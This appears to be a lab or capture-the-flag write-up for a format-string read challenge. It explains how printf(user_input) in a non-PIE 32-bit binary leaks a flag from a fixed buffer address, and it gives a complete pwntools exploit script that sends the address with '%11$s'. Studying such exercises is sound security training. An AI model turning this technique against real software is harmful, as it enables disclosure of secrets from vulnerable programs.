## Description
PIE is not used when compiling this, which is important. The flag is loaded into gbuf which is at `0x804c060`. We have another `printf(user_input)`, so this time we just send the address of the gbuf combined with `%11$s`, since the format string argument is stored where argument 11 would be. So it will print out the flag stored in gbuf.  
## Exploit
```python
#!/usr/bin/env python3

from pwn import *
import sys


context.arch = "x86"
context.bits = 32
gbuf = 0x804c060
TARGET = "/home/lab05/fmtstr-read/target"

payload = p32(gbuf) + b'%11$s'
args = [TARGET]

gdbscript = '''
init-pwndbg
b *main
c
'''

if '-d' in sys.argv: 
    p = gdb.debug(args, env={}, gdbscript=gdbscript)
else: 
    p = process(args, env={}) 

p.sendline(payload)
p.interactive()
```
